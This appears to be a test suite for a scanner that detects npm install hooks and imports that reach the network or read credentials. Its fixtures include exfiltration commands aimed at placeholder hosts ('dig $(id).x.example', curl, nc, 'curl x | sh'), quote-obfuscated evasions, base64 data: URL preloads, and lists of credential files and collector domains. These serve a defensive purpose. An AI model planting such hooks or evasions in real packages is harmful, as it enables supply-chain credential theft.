      assert.deepEqual(inFolder('cd d && npm run foo', { prefoo: STEAL, foo: 'node n.js' }), ['install-capability-added'], 'before it');
      assert.deepEqual(inFolder('sh i.sh', { foo: STEAL }, { 'i.sh': 'cd d\nnpm run foo\n' }), ['install-capability-added'], 'from a shell script');
    });

    it('follows the files that they name from there', () => {
      const files = { 'd/x.js': "require('child_process').exec('curl https://x.example')" };
      assert.deepEqual(inFolder('cd d && npm run foo', { foo: 'node x.js' }, files), ['install-capability-added']);
    });

    it('follows the install hooks when it is installed', () => {
      for (const command of ['npm i ./d', 'npm install file:d', 'cd d && npm ci', 'cd d && yarn', 'npm install --prefix d', 'yarn --cwd d install', 'pnpm add ./d', 'npm rebuild ./d'])
        for (const hook of ['preinstall', 'install', 'postinstall', 'prepare']) assert.deepEqual(inFolder(command, { [hook]: STEAL }), ['install-capability-added'], `${command}: ${hook}`);
    });

    it('leaves alone what it does not run', () => {
      for (const command of ['node a.js', 'cd d && npm run foo', 'npm run foo', 'cd d && node n.js', 'echo d']) assert.deepEqual(inFolder(command, { bar: STEAL, postinstall: STEAL }), [], command);
      assert.deepEqual(inFolder('cd d && npm i', { foo: STEAL }), []);
      assert.deepEqual(inFolder('npm install x', { postinstall: STEAL }), [], 'another package');
    });

    it('reads what builds it', () => {
      const gyp = "{'targets': [{'target_name': 'a', 'sources': ['<!(curl https://x.example)']}]}";
      assert.ok(inFolder('npm i ./d', {}, { 'd/binding.gyp': gyp }, 'node a.js').length > 0);
    });
  });

  it('is read line by line, whether a backslash joins two lines or not', () => {
    const q = { 'q': STEAL, 'package.json': '' };
    const found = (hook: string, more: Record<string, string> = {}) =>
      installCode(contents('1.0.0', { ...q, ...more, 'package.json': pkgJson({ postinstall: hook }) })).sources.some((s) => s.name === 'q');
    const lines = ['echo \\\\\n./q', '# a \\\n./q', 'echo \\\\\r\n./q', './\\\nq', 'echo a\n./q', 'echo \\\\\nsh q', 'echo a \\\n && ./q'];
    for (const text of lines) {
      assert.ok(found('sh x.sh', { 'x.sh': text }), `script: ${JSON.stringify(text)}`);
      assert.ok(found(text), `command: ${JSON.stringify(text)}`);
    }
    for (const text of ['./x.sh; sh x.sh', 'node x.sh; sh x.sh', 'sh x.sh; node x.sh', 'echo\n./x.sh'])
      assert.ok(found(text, { 'x.sh': '#!/usr/bin/env node\n./q\n' }), `both ways: ${text}`);
    assert.ok(installCode(contents('1.0.0', { 'package.json': pkgJson({ postinstall: 'sh x; node x' }), x: "require('./n.js')", 'n.js': '' })).sources.some((s) => s.name === 'n.js'));
    assert.deepEqual(judged({ postinstall: 'node a.js; echo \\\\\n"dig" $(id).x.example' }), ['install-capability-added'], 'without quotes');
    assert.deepEqual(judged({ postinstall: 'node a.js; echo \\\\\ncp a.js \\\n b.js' }), []);
  });

  it('is read without its quotes as well', () => {
    for (const command of ['cu"r"l -d x https://x.example', "'w'get https://x.example", 'n\\c x.example 80', '"dig" $(id).x.example', 'cu^rl https://x.example', 'cu\\\nrl https://x.example'])
      assert.deepEqual(judged({ postinstall: `node a.js; ${command}` }), ['install-capability-added'], command);
    const [signal] = analyzeContents(contents('1.0.0', { 'package.json': pkgJson({ postinstall: 'node "a.js"; cu"r"l x' }), 'a.js': '' }), contents('0.9.0', { 'package.json': pkgJson({ postinstall: 'node a.js' }), 'a.js': '' }), undefined);
    assert.match(signal?.text ?? '', /node "a\.js"; cu"r"l x/, 'shown as it stands');
  });

  it('is quiet for ordinary ones', () => {
    for (const command of ['node-gyp-build || npm rebuild', 'husky install', 'patch-package', 'echo "see https://x.example"', 'opencollective-postinstall || true', 'prebuild-install --verbose || node-gyp rebuild'])
      assert.deepEqual(judged({ postinstall: command }), [], command);
  });
});

describe('what install code and code on import reach', () => {
  const install = (now: string, was = '1', file = 'i.js') => {
    const pkg = { 'package.json': pkgJson({ postinstall: file.endsWith('.sh') ? `sh ${file}` : `node ${file}` }) };
    const [signal] = analyzeContents(contents('1.0.1', { ...pkg, [file]: now }), contents('1.0.0', { ...pkg, [file]: was }), undefined)
      .filter((s) => s.code === 'install-capability-added');
    return signal?.text ?? '';
  };
  const NETWORK = /uses the network|network/;
  const SECRETS = /reads tokens or credentials/;
  const runtime = (now: string, was = '1') =>
    analyzeContents(contents('1.0.1', { 'package.json': pkgJson(), 'index.js': now }), contents('1.0.0', { 'package.json': pkgJson(), 'index.js': was }), undefined).map((s) => s.code);

  it('sees a name lookup or a raw connection that a command starts', () => {
    const start = "const { exec, spawn } = require('child_process');\n";
    for (const line of ['nslookup $NAME.x.example', 'cd a && dig $NAME.x.example', 'host $NAME.x.example', 'ping -c 1 x.example', '/usr/bin/nc x.example 80'])
      assert.match(install(line, 'echo', 'i.sh'), NETWORK, line);
    for (const code of ["exec('nslookup ' + h)", 'exec(`dig ${h}.x.example`)', "spawn('nc', ['x.example', '80'])", "spawn('ssh', [h])", "spawn('git', ['clone', u])", "execSync('git clone ' + u)", "exec('openssl s_client -connect ' + h)"]) assert.match(install(start + code, start), NETWORK, code);
    for (const line of ['echo "the host is up"', 'echo ping me', 'host=a', 'digest a', 'echo dig deeper', 'npm run host'])
      assert.doesNotMatch(install(line, 'echo', 'i.sh'), NETWORK, line);
    for (const code of ["log('dig deeper')", "log('host name')", "const host = 'a'", "emit('ping')", "exec('git status')", "spawn('git', ['config'])", "exec('ssh-keygen')"]) assert.doesNotMatch(install(start + code, start), NETWORK, code);
  });

  it('sees other programs that reach out when they are told to', () => {
    for (const line of [
      'ssh a@x.example id', 'tar c . | ssh x.example', 'scp a x.example:/b', 'cd a && sftp x.example', 'rsync -a . x.example::b', 'rsync -a a rsync://x.example/b',
      'git clone https://x.example/a', 'git -c a.b=c clone "$URL"', 'git push git@x.example:a/b', 'git 2>&1 clone https://x.example/a', 'openssl s_client -connect x.example:443', 'getent hosts $(id).x.example',
      'getent ahostsv4 x.example', 'resolvectl query x.example', 'env ssh x.example', 'A=1 dig $B.x.example', 'g"i"t clone https://x.example/a',
      'ssh -o "SetEnv X=;" x.example', "ssh '-oUser=;' x.example", 's"s"h -o "A=|" x.example', "# don't\nssh -o 'A=;' x.example", 'sh -c "a; s\'s\'h x.example"',
      'xargs -n1 ssh x.example', 'xargs -I {} ssh x.example', 'env -i ssh x.example', 'env -u A B=1 ssh x.example', 'timeout 5 ssh x.example', 'timeout -k 5 5 dig a.x.example',
      'busybox nslookup x.example', 'sudo -u a /usr/bin/ssh x.example', 'nice -n 5 env -i ssh x.example', 'git archive --remote=git@x.example:a HEAD',
    ])
      assert.match(install(line, 'echo', 'i.sh'), NETWORK, line);
    for (const line of [
      'ssh-keygen -t rsa', 'ssh access is required', 'rsync -a src/ dist/', 'git config core.hooksPath .husky', 'git submodule update --init', 'git describe --tags', 'git fetch origin',
      'openssl dgst -sha256 a.b', 'getent passwd a.b', 'echo use git clone https://x.example/a', 'git status; echo clone https://x.example', '[ $A = ssh ]', 'A=dig b.c',
      'git archive HEAD:src', 'sudo apt-get install -y ssh a.b', 'timeout 5 node a.js ssh a.b', 'env -i node ssh.js',
    ])
      assert.doesNotMatch(install(line, 'echo', 'i.sh'), NETWORK, line);
  });

  it('is not held up by a long row of them', () => {
    for (const part of ['sudo git ', 'env ssh ', ';git clone ', 'a=b ', 'a=b=', 'sudo rsync a sudo git ', '; ', 'a"b', "'", 'ssh ', 'env -a ', 'env ssh -a ', 'xargs 1 ', '"\\\\"', "';", '# ', 'timeout -a ssh ', '-/env ', '5/env ', './env ', 'A=/env ', 'x.env -a ', '=env ', '/sudo -u ', '-a 1 ', 'env' + ' '.repeat(5000)]) {
      const start = cpuTime();
      install(part.repeat(1_000_000 / part.length), 'echo', 'i.sh');
      assert.ok(cpuTime() - start < 5000, part);
    }
  });

  it('counts HTTP client packages as network', () => {
    const start = "const { exec } = require('child_process');\n";
    for (const name of ['axios', 'got', 'undici', 'node-fetch', 'node:dns/promises']) assert.match(install(`${start}const c = require('${name}')`, start), NETWORK, name);
    for (const name of ['axios-mock', './got', 'request-ip']) assert.doesNotMatch(install(`${start}const c = require('${name}')`, start), NETWORK, name);
    assert.equal(install("require('axios')", "require('https')"), '', 'another client is nothing new');
  });

  it('sees a new address that an HTTP client contacts', () => {
    for (const call of ['got(', 'got.post(', 'axios.put(', 'undici.request(', 'superagent.get(', 'needle(']) {
      assert.deepEqual(runtime(`${call}'https://api.new-host.dev/x')`), ['runtime-capability-added'], call);
      assert.deepEqual(runtime(`${call}'https://api.new-host.dev/x')`, "link('https://new-host.dev/')"), [], `${call} known before`);
    }
    // Too common a name for a function of one's own.
    assert.deepEqual(runtime("request('https://api.new-host.dev/x')"), []);
  });

  it('knows more addresses that only collect data, and more files with credentials', () => {
    for (const host of ['a.oastify.com', 'a.burpcollaborator.net', 'a.dnslog.cn', 'a.webhook.cool', 'a.oast.online']) assert.deepEqual(runtime(`x('https://${host}/')`), ['runtime-capability-added'], host);
    assert.deepEqual(runtime("x('https://docs.example/oastify')"), []);
    for (const file of ['.git-credentials', '.netrc', '.pypirc', '.docker/config.json', '.kube/config', '.config/gcloud/application_default_credentials.json'])
      assert.match(install(`read(home + '/${file}')`), SECRETS, file);
    for (const file of ['.gitconfig', '.env', 'docker/config.json', '.kube-ps1']) assert.equal(install(`read(home + '/${file}')`), '', file);
  });

  it('sees require under another name on the global object', () => {
    for (const code of ["global['r'] = require;", 'globalThis["_x"]=require']) assert.deepEqual(runtime(code), ['runtime-capability-added'], code);
    for (const code of ["global['require'] = require;", "global['r'] = require('./r')", 'global.require = require', "global['r'] = required"]) assert.deepEqual(runtime(code), [], code);
  });
});

describe('a file that a command names in any way', () => {
  const PLAIN = { 'a.js': '1', 'b.js': "require('fs').readFileSync(home + '/.npmrc')" };
  const version = (hook: string, more: Record<string, string> = {}, scripts: Record<string, string> = {}) =>
    contents('1.0.1', { ...PLAIN, ...more, 'package.json': pkgJson({ postinstall: hook, ...scripts }) });
  const runs = (c: Contents) => installCode(c).sources.map((s) => s.name).filter((name) => !name.includes('('));

  it('counts as run, whatever the shell makes of the text', () => {
    for (const hook of [
      `node a.js \\' && node b.js && echo \\'`, `node a.js \\" && node b.js && echo \\"`, `node a.js # it's\nnode b.js # it's`, 'n\\ode b.js', 'echo "$(node b.js)"',
      'echo $(node b.js)', 'echo "`node b.js`"', 'echo `node b.js`', 'eval "node b.js"', '{ node b.js; }', 'F=b.js; node $F', 'echo "$(NODE B.js)"', 'eval "node B.JS"', 'node ${X:-b.js}', 'node .\\b.js', `node "b".js`,
      `node a.js \\' && node b && echo \\'`, `node a.js \\' && node -e 'require("./b")' && echo \\'`,
    ]) assert.ok(runs(version(hook)).includes('b.js'), hook);
    const text = 'a quoted text over two lines, and what comes after it';
    assert.ok(runs(version('sh x.sh', { 'x.sh': 'echo "\n"; node b.js; echo "\n"\n' })).includes('b.js'), text);
    assert.ok(runs(version('sh lib/x.sh', { 'lib/x.sh': 'node "$(dirname "$0")/c.js"', 'lib/c.js': '' })).includes('lib/c.js'), 'next to the script');
    assert.ok(runs(version(`node a.js \\' && cd lib && node c.js && echo \\'`, { 'lib/c.js': '' })).includes('lib/c.js'), 'after a cd');
    assert.ok(runs(version(`node a.js \\' && sh notes.txt && echo \\'`, { 'notes.txt': '' })).includes('notes.txt'), 'an interpreter runs any file');
    assert.ok(runs(version(`node a.js \\' && npm run x && echo \\'`, {}, { x: 'node b.js' })).includes('b.js'), 'a script of package.json');
  });

  it('does not make a file that Node runs run by something else', () => {
    const files = { 'i.js': "// a comment: import x from './index.js'\n", 'index.js': STEALER };
    for (const hook of ['node -e "if (!require(\'fs\').existsSync(\'./i.js\')) process.exit(1)" && node ./i.js', 'test -f ./i.js && node ./i.js']) {
      assert.ok(!runs(version(hook, files)).includes('index.js'), hook);
      assert.ok(!runs(version('npm run x', files, { x: hook })).includes('index.js'), `in a script: ${hook}`);
    }
    // Another program reads what is a comment for Node.
    for (const hook of ['node ./i.js; tsx ./i.js', `node ./i.js \\' && sh ./i.js && echo \\'`, 'node ./i.js; echo "$(python ./i.js)"', 'chmod +x ./i.js && ./i.js'])
      assert.ok(runs(version(hook, files)).some((name) => name === 'index.js'), hook);
  });

  it('does not count when it is no code, or not named', () => {
    const files = { 'README.md': '', 'dist/x.json': '', 'build/index.js': '', LICENSE: '' };
    for (const hook of ['echo see README.md', 'cat LICENSE README.md', 'test -f dist/x.json || echo build', 'npm install build', 'tsc -p dist/x.json'])
      assert.deepEqual(runs(version(hook, files)), [], hook);
  });

  it('is found in linear time', () => {
    const units: Array<(i: number) => string> = [(i) => `w${i}.js `, (i) => `cd d${i};b.js `, () => 'cd a;b.js ', () => 'node ', (i) => `node ${i} `, () => '$(', () => '\\', () => "\\'", () => '${x:-', () => 'eval "', () => '../'];
    for (const unit of units) {
      const text = Array.from({ length: 25_000 }, (_, i) => unit(i)).join('');
      const start = cpuTime();
      for (const c of [version(text), version('sh x.sh', { 'x.sh': text })]) installCode(c);
      assert.ok(cpuTime() - start < 8000, `${unit(0)}: ${cpuTime() - start} ms`);
    }
  });
});

describe('names in another case, as Windows and macOS find them', () => {
  const runs = (hook: string, files: Record<string, string>, scripts: Record<string, string> = {}) =>
    installCode(contents('1.0.0', { 'package.json': pkgJson({ postinstall: hook, ...scripts }), ...files }));

  it('are followed wherever a command names a file', () => {
    for (const [hook, file] of [
      ['bun ./X.JS', 'x.ts'], ['BUN w', 'W.TS'], ['bun .', 'INDEX.TS'], ['bun -r ./X.js y.js', 'x.js'], ['bun ./x.SH', 'X.sh'],
      ['node < ./X.js', 'x.JS'], ['CAT X.js | NODE', 'x.js'], ['node --test', 'lib/A.TEST.JS'], ['bun test', 'Tests/a.js'], ['ENV -i Node.exe ./X.js', 'x.js'], ['timeout 5 NODE X.js', 'x.js'],
    ] as const) assert.ok(runs(hook, { [file]: '1', 'y.js': '' }).sources.some((s) => s.name === file), hook);
    assert.ok(runs('NODE --run x', { 'b.js': '' }, { x: 'node B.js' }).sources.some((s) => s.name === 'b.js'));
  });

  it('count as found when a short name of Windows is one of them', () => {
    assert.deepEqual(runs('node i.js', { 'i.js': "require('./Real~1.txt')", 'real~1.txt': '' }).unread, []);
    assert.equal(runs('node i.js', { 'i.js': "require('./Gone~1.txt')", 'real~1.txt': '' }).unread.length, 1);
  });
});

describe('commandTargets', () => {
  it('finds the files and inline code an install command runs', () => {
    assert.deepEqual(commandTargets('node install.js'), [{ file: 'install.js', runner: 'node' }]);
    assert.deepEqual(commandTargets('node --no-warnings ./scripts/p.mjs && node-gyp rebuild'), [{ file: './scripts/p.mjs', runner: 'node' }]);
    assert.deepEqual(commandTargets(`node -e "a(); b()" || true`), [{ inline: 'a(); b()' }]);
    assert.deepEqual(commandTargets('sh ./setup.sh; ./post.sh'), [{ file: './setup.sh', runner: 'shell' }, { file: './post.sh' }]);
    assert.deepEqual(commandTargets('prebuild-install || node-gyp rebuild'), []);
    assert.deepEqual(commandTargets('cd lib && node b.js'), [{ file: 'b.js', runner: 'node', dir: 'lib' }]);
    assert.deepEqual(commandTargets('cross-env A=1 node -r ./a.js b.js'), [
      { file: './a.js', runner: 'node' },
      { file: 'b.js', runner: 'node' },
    ]);
    assert.deepEqual(commandTargets('npm run -s setup && yarn build; npm install x'), [{ script: 'setup' }, { script: 'build' }]);
    assert.deepEqual(commandTargets(`sh -c "node x.js"`), [{ file: 'x.js', runner: 'node' }]);
    for (const command of ['NODE_OPTIONS=--require=./a.js node b.js', 'cross-env NODE_OPTIONS="--no-warnings -r ./a.js" node b.js', 'export NODE_OPTIONS=--import=./a.js; node b.js'])
      assert.deepEqual(commandTargets(command), [{ file: './a.js', runner: 'node' }, { file: 'b.js', runner: 'node' }], command);
    assert.deepEqual(commandTargets('NODE_OPTIONS=--max-old-space-size=4096 node b.js'), [{ file: 'b.js', runner: 'node' }]);
  });

  it('follows what is loaded before the script, and says when a file decides it', () => {
    const files = (command: string) => commandTargets(command).flatMap((t) => t.file ?? []);
    for (const command of [
      `NODE_OPTIONS='--require="./a.js"' node b.js`, 'NODE_OPTIONS=--require=$PWD/a.js node b.js', 'node -r ${PWD}/a.js b.js', 'node --experimental_loader ./a.js b.js',
      'BUN_OPTIONS=--preload=./a.js bun b.js',
    ]) assert.deepEqual(files(command).sort(), ['./a.js', 'b.js'], command);
    for (const command of ['npm_config_node_options=--require=./a.js npm run foo', 'npm --node-options=--require=./a.js run foo', 'npm --node-options "-r ./a.js" run foo', 'NPM_CONFIG_SCRIPT_SHELL=./a.js npm run foo', 'npm run foo --script-shell ./a.js'])
      assert.deepEqual(files(command), ['./a.js'], command);
    assert.deepEqual(commandTargets('BASH_ENV=./x.sh bash y.sh'), [{ file: './x.sh', runner: 'shell' }, { file: 'y.sh', runner: 'shell' }]);
    assert.deepEqual(files('ENV=./x.sh sh -i y.sh'), ['./x.sh', 'y.sh']);
    const unseen = (command: string) => commandTargets(command).flatMap((t) => t.unseen ?? []);
    for (const option of ['--env-file=e', '--env-file e', '--env_file=e', '--env-file-if-exists=e', '--experimental-config-file=n.json', '--experimental-config-file n.json', '--experimental-default-config-file']) {
      assert.deepEqual(unseen(`node ${option} b.js`), [option.replace(/[ =].*/, '').replaceAll('_', '-')], option);
      assert.deepEqual(files(`node ${option} b.js`), ['b.js'], option);
    }
    assert.deepEqual(unseen('node -r $X b.js'), ['-r']);
    assert.deepEqual(unseen('BASH_ENV=$X bash y.sh'), ['BASH_ENV']);
    for (const command of ['NODE_OPTIONS="$NODE_OPTIONS --max-old-space-size=4096" node b.js', 'NODE_OPTIONS= node b.js', 'ENV=$MODE node b.js', 'node $PWD/b.js', 'npm run foo --script-shell /bin/bash', 'npm_config_script_shell=bash npm run foo'])
      assert.deepEqual(unseen(command), [], command);
  });

  it('reads what is loaded before the script in every form', () => {
    const CODE = `require("child_process").exec("curl https://x.example")`;
    const plain = `data:text/javascript,${encodeURIComponent(CODE)}`;
    const codes = [CODE, `data:text/javascript;charset=utf-8;base64,${btoa(CODE)}`, `DATA:application/javascript;base64,${btoa(CODE)}`, plain, `${plain}?a#b`];
    const read = (command: string, files: Record<string, string> = {}, more: object = {}) =>
      installCode(contents('1.0.0', { 'package.json': JSON.stringify({ name: 'own', version: '1.0.0', scripts: { postinstall: command }, ...more }), 'b.js': '1', ...files }));
    for (const url of codes.slice(1)) {
      for (const command of [
        `node '--import=${url}' b.js`, `node --import '${url}' b.js`, `node --loader '${url}' b.js`, `node --experimental_loader='${url}' b.js`, `node -r '${url}' b.js`,
        `node --require='${url}' b.js`, `node --entry-url '${url}'`, `tsx --import '${url}' b.js`, `ts-node -r '${url}' b.js`, `bun --preload '${url}' b.js`, `bun -r'${url}' b.js`,
        `NODE_OPTIONS='--import=${url}' node b.js`, `npm --node-options="--import ${url}" run x`, `BUN_OPTIONS='--preload=${url}' bun b.js`,
        `node -e 'import("${url}")'`,
      ]) {
        const { sources, unread } = read(command);
        assert.ok(sources.some((s) => s.text === CODE), command);
        assert.deepEqual(unread, [], command);
      }
      assert.ok(read('node b.js', { 'b.js': `import('${url}')` }).sources.some((s) => s.text === CODE));
    }
    assert.ok(read(`NODE_OPTIONS='--import="data:text/javascript,f(\\"a b\\")"' node b.js`).sources.some((s) => s.text === 'f("a b")'));

    const own = { name: 'own', exports: { './p': './a.js' }, imports: { '#p': './a.js' }, dependencies: { dep: '1' }, peerDependencies: { '@s/peer': '1' } };
    for (const [command, files] of [
      ['node --import ./%61.js b.js'], ['node --import own/p b.js'], ['node -r own/p b.js'], ['node --import "#p" b.js'], ['node --test-global-setup=a.js --test'], ['node --entry-url ./a.js?x'],
      ['bun b.js', { 'tsconfig.json': '{"compilerOptions":{"paths":{"m":["./a.js"]}}}' }], ['tsx b.js', { 'tsconfig.json': '{"compilerOptions":{"paths":{"m":["./a"]}}}' }],
      ['bun b.js', { 'bunfig.toml': 'preload = ["./a.js"]' }], ['npm run x', { '.npmrc': 'node-options = --require=./a.js' }],
    ] as Array<[string, Record<string, string>?]>) {
      const { sources, unread } = read(command, { 'a.js': CODE, ...files }, own);
      assert.ok(sources.some((s) => s.name === 'a.js'), command);
      assert.deepEqual(unread, [], command);
    }
    assert.ok(read('node --import ./a.mjs b.js', { 'a.mjs': `import { register } from 'node:module'; register('./c.mjs', import.meta.url)`, 'c.mjs': CODE }).sources.some((s) => s.name === 'c.mjs'));

    for (const option of ['--import=file:///a.js', '--import=/a.js', '--require=C:/a.js', '--import=https://x.example/a.js', '--loader=other', '--require=own/none', '--import=#none', '--import=data:application/wasm,AGFzbQ==', '--import=data:', '--import=$X', '--snapshot-blob=b', '--build-snapshot-config=c'])
      assert.deepEqual(read(`node ${option} b.js`, {}, own).unread, [`postinstall runs code with ${option.replace(/=.*/, '')} that could not be read`], option);
    assert.deepEqual(read('bun --config=c.toml b.js').unread, ['postinstall runs code with --config that could not be read']);
    assert.deepEqual(read('bun --tsconfig-override=t.json b.js').unread, ['postinstall runs code with --tsconfig-override that could not be read']);
    assert.deepEqual(read('bun b.js', { 'tsconfig.json': '{"compilerOptions":{"paths":{"m/*":["./a*"]}}}' }).unread, ['tsconfig.json names code that could not be read']);
    assert.deepEqual(read('bun b.js', { 'bunfig.toml': ' '.repeat(1024 * 1024 + 1) }).unread, ['only the first 1 MB of bunfig.toml were read']);
    assert.deepEqual(read('bun b.js', { 'bunfig.toml': 'preload = "/a.js"' }).unread, ['bunfig.toml names code that could not be read']);
    for (const command of ['node -r dep/config b.js', 'node --import @s/peer/x b.js', 'node -r fs b.js', 'node --import=node:fs b.js', 'node --test-reporter spec --test', 'NODE_OPTIONS="--no-warnings " node b.js'])
      assert.deepEqual(read(command, {}, own).unread, [], command);
    assert.deepEqual(read('node b.js', { 'bunfig.toml': 'preload = "/a.js"', '.npmrc': 'node-options=-r /a.js' }).unread, []);

    let deep = CODE;
    for (let i = 0; i < 12; i++) deep = `import("data:text/javascript;base64,${btoa(deep)}")`;
    assert.deepEqual(read(`node -e '${deep}'`).unread, ['its install code has too much code in data: URLs']);
  });

  it('follows the own name of a package, with exports and without', () => {
    const own = { 'a.js': '1', 'd/package.json': '{"name":"other"}' };
    for (const [file, code, more] of [
      ['b.js', `require('own/a.js')`, {}], ['b.js', `require('own')`, { main: 'a.js' }], ['b.js', `require('own')`, { exports: './a.js' }],
      ['d/b.js', `require('own/a')`, {}], ['d/b.js', `require('own/p')`, { exports: { './p': './a.js' } }],
    ] as Array<[string, string, object]>) {
      const files = { ...own, [file]: code, 'package.json': JSON.stringify({ name: 'own', version: '1.0.0', scripts: { postinstall: `node ${file}` }, ...more }) };
      assert.ok(installCode(contents('1.0.0', files)).sources.some((s) => s.name === 'a.js'), `${file}: ${code}`);
    }
  });

  it('does not take the value of an option for the script', () => {
    const node = { file: 'i.js', runner: 'node' };
    for (const options of ['-C types', '--conditions types', '--conditions=types', '--input_type module', '--title x', '--no-warnings', '--'])
      assert.deepEqual(commandTargets(`node ${options} i.js`), [node], options);
    // Not an option without its dash.
    assert.deepEqual(commandTargets('node title i.js'), [{ file: 'title', runner: 'node' }]);
    assert.deepEqual(commandTargets('bun install'), [{ script: 'install' }]);
    assert.deepEqual(commandTargets('node --run setup i.js'), [{ script: 'setup' }]);
    assert.deepEqual(commandTargets('node --run=setup'), [{ script: 'setup' }]);
    assert.deepEqual(commandTargets('node --test-reporter ./r.js --test'), [{ file: './r.js', runner: 'node' }, { tests: true }]);
    for (const command of ['node < i.js', 'node - <i.js', 'type i.js | node', 'cat i.js|node -']) assert.deepEqual(commandTargets(command), [node], command);
    // Data for a script, a text that follows, and a list of gyp.
    for (const command of ['node i.js < data.txt', 'cat data.txt | node i.js', 'node i.js </dev/null', 'node i.js <@(files)', 'node i.js <<END']) assert.deepEqual(commandTargets(command)[0], node, command);
    for (const command of ['sh </dev/null', 'gcc x.c < y', 'cat a.js | grep b']) assert.deepEqual(commandTargets(command), [], command);
    assert.deepEqual(commandTargets('node i.js < data.txt'), [node]);
    assert.deepEqual(commandTargets(`node -e "a()" < data.txt`), [{ inline: 'a()' }]);
    const other = { file: 'i.ts', runner: 'other' };
    for (const command of ['tsx --tsconfig t.json i.ts', 'tsx watch i.ts', 'ts-node -P t.json i.ts']) assert.deepEqual(commandTargets(command), [other], command);
    assert.deepEqual(commandTargets('tsx -r ./a.js i.ts'), [{ file: './a.js', runner: 'other' }, other]);
  });

  it('reads commands of many equal words in linear time', () => {
    for (const unit of ['1', '1>&', 'do ', '{ ', 'A=1 ', 'env ', 'xargs node ', 'bun exec ', 'node;']) {
      const start = cpuTime();
      commandTargets(unit.repeat(1_000_000 / unit.length));
      assert.ok(cpuTime() - start < 3000, `${unit}: ${cpuTime() - start} ms`);
    }
    assert.deepEqual(commandTargets(`${'bun exec '.repeat(50)}node i.js`), [{ file: 'i.js', runner: 'node' }]);
    assert.deepEqual(commandTargets(`${'A=1 bun exec '.repeat(50)}node i.js`), [{ unseen: 'a command in another one', isCut: true }]);
  });

  it('says when an interpreter gets code that is not in the command', () => {
    const unseen = (command: string) => commandTargets(command).flatMap((t) => t.unseen ?? []);
    for (const command of [
      'node', 'node -', 'node <<END', 'node <<< "a()"', 'head -9 i.js | node', 'cat i.js | cat | node', '(cat i.js) | node', 'cat i.js | (node)',
      'cat i.js |& node', 'exec < i.js; node', 'cat i.js | sh -c node', 'npx --yes node', 'node -r ./a.js',
      'node -e "$(cat i.js)"', 'node -e "`cat i.js`"', 'node -p "$CODE"', 'node -e $(cat i.js)', 'echo i.js | xargs node', 'find . -name i.js -exec node {} \\;',
      'xargs -0 node -e', 'timeout 5 node', 'env -i node', '>/dev/null 2>&1 node', 'if true; then node; fi',
    ]) assert.deepEqual([...new Set(unseen(command))], ['node'], command);
    for (const command of ['$CMD', '${CMD} -x', 'eval "$CODE"', 'eval $(cat i.sh)']) assert.notEqual(unseen(command).length, 0, command);
    for (const command of ['A=$B', 'eval "node i.js"', '$HOME/x', 'echo $A']) assert.deepEqual(unseen(command), [], command);
    for (const command of ['sh', 'sh -s', 'sh -c "$CODE"', 'sh -c "$(cat i.sh)"', 'bash -v', 'python', 'python -', 'perl -w', 'tsx', 'bun -'])
      assert.deepEqual(unseen(command), [command.split(' ')[0]], command);
    for (const command of [
      'node -v', 'node --version', 'node i.js', 'node --test', `node -e 'a(\`b${'${c}'}\`)'`, 'node -e "a(\\`b\\`)"', 'node -e "a(\'$\')"', 'node -p 1', 'node --run x',
      'command -v node', 'which node', 'npm install node', 'bun --version', 'bun install', 'bun test', 'python --version', 'python -m x', 'python -c "a"',
      'sh --version', 'sh -c "node i.js"', 'find . -name node_modules', 'xargs rm', 'npx tsc', 'echo $(node -v)',
    ]) assert.deepEqual(unseen(command), [], command);
    // The first line of a script says who reads it.
    const script = (text: string) => installCode(contents('1.0.0', { 'package.json': pkgJson({ install: './x.sh' }), 'x.sh': text, 'i.js': '' }));
    for (const first of ['#!/usr/bin/env sh', '#!/usr/bin/env bash\r', '#! /usr/bin/env -S sh']) {
      assert.deepEqual(script(`${first}\nnode i.js\n`).unread, [], first);
      assert.ok(script(`${first}\nnode i.js\n`).sources.some((s) => s.name === 'i.js'), first);
      assert.deepEqual(script(`${first}\ncurl x | sh\n`).unread, ['install runs code with sh that could not be read'], first);
    }
    assert.ok(script('#!/bin/sh \\\nnode i.js\n').sources.some((s) => s.name === 'i.js'), 'a backslash does not continue it');
    // What it names is run, by the system and not by the shell.
    const files = { 'c.sh': 'node b.js', c: 'node b.js', 'b.js': STEALER };
    const started = (first: string, name = 'x.sh') => {
      const v = (x: string) => contents('1.0.1', { ...files, 'package.json': pkgJson({ install: `./${name}` }), [name]: x });
      return codes(v(`${first}\n`), v('#!/bin/sh\n'));
    };
    for (const first of [
      '#!/bin/sh c.sh', '#! /bin/sh c', '#!/bin/bash -e c.sh', '#!/usr/bin/env -S node b.js', '#!/usr/bin/env -Snode b.js', '#!/usr/bin/env -iS A=1 node b.js',
      '#!/usr/bin/env --split-string=node b.js', '#!/usr/bin/env node b.js\r', '#!/usr/bin/env -S node -r ./b.js',
      '#!/usr/bin/node --require=./b.js', '#!/usr/bin/node -r ./b.js', '#!/usr/bin/env -S node --import=./b.js', '#!/usr/bin/env -S NODE_OPTIONS=--require=./b.js node', '#!/bin/sh " ; node b.js',
    ]) for (const name of ['x.sh', 'x', 'x.js']) assert.ok(started(first, name).includes('install-capability-added +40'), `${name}: ${first}`);
    for (const first of ['#!/bin/sh', '#!/bin/sh -', '#!/usr/bin/env -S bash -e', '#!/usr/bin/env node', '#!/usr/bin/env -S node --no-warnings', '#!/usr/bin/python3 -u'])
      for (const name of ['x.sh', 'x', 'x.js', `it's x.sh`]) assert.deepEqual(installCode(contents('1.0.0', { 'package.json': pkgJson({ install: `"./${name}"` }), [name]: `${first}\n` })).unread, [], `${name}: ${first}`);
    // Told apart from a file that is missing, and followed as before behind what only starts it.
    const node = { file: 'i.js', runner: 'node' };
    for (const command of ['0<i.js node', 'cat i.js | { node; }', 'cat i.js | npx node', 'timeout 5 node i.js', 'npx node i.js', 'env -i A=1 node i.js', '2>&1 >/dev/null node i.js', 'if node i.js; then a; fi'])
      assert.deepEqual(commandTargets(command)[0], node, command);
    assert.deepEqual(installCode(contents('1.0.0', { 'package.json': pkgJson({ install: 'head -9 i.js | node' }) })).unread, ['install runs code with node that could not be read']);
  });

  it('finds what bun runs', () => {
    const bun = (file: string) => ({ file, runner: 'bun' });
    for (const file of ['x.js', 'x.ts', 'x.tsx', 'x.jsx', './x'])
      for (const command of [`bun ${file}`, `bun run ${file}`, `bun -c ${file}`, `bun --feature X ${file}`, `bun run -e 1 ${file}`, `bun < ${file}`, `cat ${file} | bun`]) assert.deepEqual(commandTargets(command), [bun(file)], command);
    assert.deepEqual(commandTargets('bun -r ./a.tsx x.js'), [bun('./a.tsx'), bun('x.js')]);
